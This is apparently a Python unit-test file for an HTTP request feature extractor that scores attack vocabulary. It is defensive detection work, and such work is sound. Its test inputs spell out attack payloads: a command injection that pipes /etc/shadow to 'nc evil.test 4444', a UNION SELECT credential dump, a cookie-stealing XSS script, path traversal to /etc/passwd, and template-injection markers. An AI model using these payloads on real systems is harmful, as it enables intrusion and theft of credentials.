from __future__ import annotations

import unittest

import numpy as np

from core.contracts import SUPPORTED_FEATURE_SCHEMA_VERSIONS
from core.features import (
    FEATURE_NAMES_V1,
    FEATURE_NAMES_V2,
    Preprocessor,
    extract_raw_features,
    feature_names_for,
)

_LF_REQUEST = (
    "GET /blog/post?id=7 HTTP/1.1\n"
    "Host: shop.example.test\n"
    "User-Agent: Mozilla/5.0\n"
    "Accept: text/html\n"
    "\n"
)
_CRLF_REQUEST = _LF_REQUEST.replace("\n", "\r\n")


_VOCAB_NAMES = FEATURE_NAMES_V2[FEATURE_NAMES_V2.index("log_sql_keyword"):FEATURE_NAMES_V2.index("log_attack_vocab_total")]


def _value(vector: np.ndarray, name: str) -> float:
    return float(vector[FEATURE_NAMES_V2.index(name)])


class FeatureSchemaRegistryTests(unittest.TestCase):
    def test_supported_versions_include_v1_v2_and_v3(self) -> None:
        self.assertEqual(SUPPORTED_FEATURE_SCHEMA_VERSIONS, (1, 2, 3))

    def test_v1_keeps_its_36_feature_layout(self) -> None:
        self.assertEqual(len(FEATURE_NAMES_V1), 36)
        self.assertEqual(feature_names_for(1), FEATURE_NAMES_V1)
        vector = extract_raw_features(_LF_REQUEST, schema_version=1)
        self.assertEqual(vector.shape, (36,))

    def test_v1_still_sees_carriage_returns(self) -> None:
        lf = extract_raw_features(_LF_REQUEST, schema_version=1)
        crlf = extract_raw_features(_CRLF_REQUEST, schema_version=1)
        self.assertFalse(np.array_equal(lf, crlf))

    def test_v2_has_54_features(self) -> None:
        self.assertEqual(len(FEATURE_NAMES_V2), 54)
        self.assertEqual(extract_raw_features(_LF_REQUEST, schema_version=2).shape, (54,))

    def test_unknown_schema_version_is_rejected(self) -> None:
        with self.assertRaises(Exception):
            extract_raw_features(_LF_REQUEST, schema_version=4)


class LineEndingTests(unittest.TestCase):
    def test_v2_vectors_are_identical_for_lf_and_crlf(self) -> None:
        lf = extract_raw_features(_LF_REQUEST, schema_version=2)
        crlf = extract_raw_features(_CRLF_REQUEST, schema_version=2)
        np.testing.assert_array_equal(lf, crlf)

    def test_v2_vectors_match_for_an_attack_with_a_body(self) -> None:
        lf = "POST /tools/ping HTTP/1.1\nHost: a.test\nContent-Length: 40\n\nhost=127.0.0.1;cat /etc/shadow | nc evil.test 4444"
        crlf = lf.replace("\n", "\r\n")
        np.testing.assert_array_equal(
            extract_raw_features(lf, schema_version=2), extract_raw_features(crlf, schema_version=2)
        )

    def test_standardised_vectors_match_after_fitting(self) -> None:
        pre = Preprocessor.fit([_LF_REQUEST, _CRLF_REQUEST, "GET / HTTP/1.1\r\nHost: a\r\n\r\n"], schema_version=2)
        np.testing.assert_array_equal(pre.transform_one(_LF_REQUEST), pre.transform_one(_CRLF_REQUEST))


class AttackVocabularyTests(unittest.TestCase):
    def test_percent_encoded_quote_is_counted_as_a_quote(self) -> None:
        raw = "GET /a%27b HTTP/1.1\nHost: a.test\n\n"
        vector = extract_raw_features(raw, schema_version=2)
        self.assertGreater(_value(vector, "log_single_quote"), 0.0)
        self.assertGreaterEqual(_value(vector, "decode_layers"), 1.0)

    def test_union_select_scores_sql_keyword(self) -> None:
        raw = "GET /products/view?id=7%20UNION%20SELECT%20username,password_hash,NULL%20FROM%20users-- HTTP/1.1\nHost: a.test\n\n"
        vector = extract_raw_features(raw, schema_version=2)
        self.assertGreater(_value(vector, "log_sql_keyword"), 0.0)
        self.assertGreater(_value(vector, "log_sql_comment"), 0.0)

    def test_script_tag_scores_xss(self) -> None:
        raw = "GET /c?a=<script>document.location='x'+document.cookie</script> HTTP/1.1\nHost: a.test\n\n"
        vector = extract_raw_features(raw, schema_version=2)
        self.assertGreater(_value(vector, "log_xss_tag"), 0.0)
        self.assertGreater(_value(vector, "log_xss_script"), 0.0)

    def test_traversal_and_sensitive_path(self) -> None:
        raw = "GET /download?file=../../../../etc/passwd HTTP/1.1\nHost: a.test\n\n"
        vector = extract_raw_features(raw, schema_version=2)
        self.assertGreater(_value(vector, "log_traversal_sequence"), 0.0)
        self.assertGreater(_value(vector, "log_sensitive_path"), 0.0)

    def test_encoded_traversal_in_path_is_decoded(self) -> None:
        raw = "GET /static/..%2f..%2f..%2fetc%2fpasswd HTTP/1.1\nHost: a.test\n\n"
        vector = extract_raw_features(raw, schema_version=2)
        self.assertGreater(_value(vector, "log_traversal_sequence"), 0.0)
        self.assertGreater(_value(vector, "log_sensitive_path"), 0.0)

    def test_shell_chaining_scores_shell_command(self) -> None:
        raw = "POST /tools/ping HTTP/1.1\nHost: a.test\n\nhost=127.0.0.1;cat /etc/shadow | nc evil.test 4444"
        vector = extract_raw_features(raw, schema_version=2)
        self.assertGreater(_value(vector, "log_shell_command"), 0.0)

    def test_template_markers(self) -> None:
        raw = "GET / HTTP/1.1\nHost: a.test\nCookie: lang=en%7B%7B7*7%7D%7D; g=%24%7B7*7%7D\n\n"
        vector = extract_raw_features(raw, schema_version=2)
        self.assertGreater(_value(vector, "log_template_marker"), 0.0)

    def test_total_is_log1p_of_the_summed_vocabulary_counts(self) -> None:
        raw = "GET /a?x=<script>alert(1)</script>&f=../../etc/passwd HTTP/1.1\nHost: a.test\n\n"
        vector = extract_raw_features(raw, schema_version=2)
        self.assertEqual(len(_VOCAB_NAMES), 14)
        expected = np.log1p(sum(np.expm1(_value(vector, name)) for name in _VOCAB_NAMES))
        self.assertGreater(expected, 0.0)
        self.assertAlmostEqual(_value(vector, "log_attack_vocab_total"), float(expected), places=12)

    def test_total_sees_an_attack_that_no_single_group_dominates(self) -> None:
        raw = "GET / HTTP/1.1\nHost: a.test\nCookie: lang=en%7B%7B7*7%7D%7D\n\n"
        vector = extract_raw_features(raw, schema_version=2)
        self.assertGreater(_value(vector, "log_attack_vocab_total"), 0.0)

    def test_normal_request_has_no_attack_vocabulary(self) -> None:
        raw = (
            "GET /shop/search?q=wireless+headphones&sort=price_asc&page=2 HTTP/1.1\n"
            "Host: shop.example.test\nUser-Agent: Mozilla/5.0\nAccept: text/html\n\n"
        )
        vector = extract_raw_features(raw, schema_version=2)
        for name in _VOCAB_NAMES + ("log_attack_vocab_total",):
            self.assertEqual(_value(vector, name), 0.0, name)


if __name__ == "__main__":
    unittest.main()
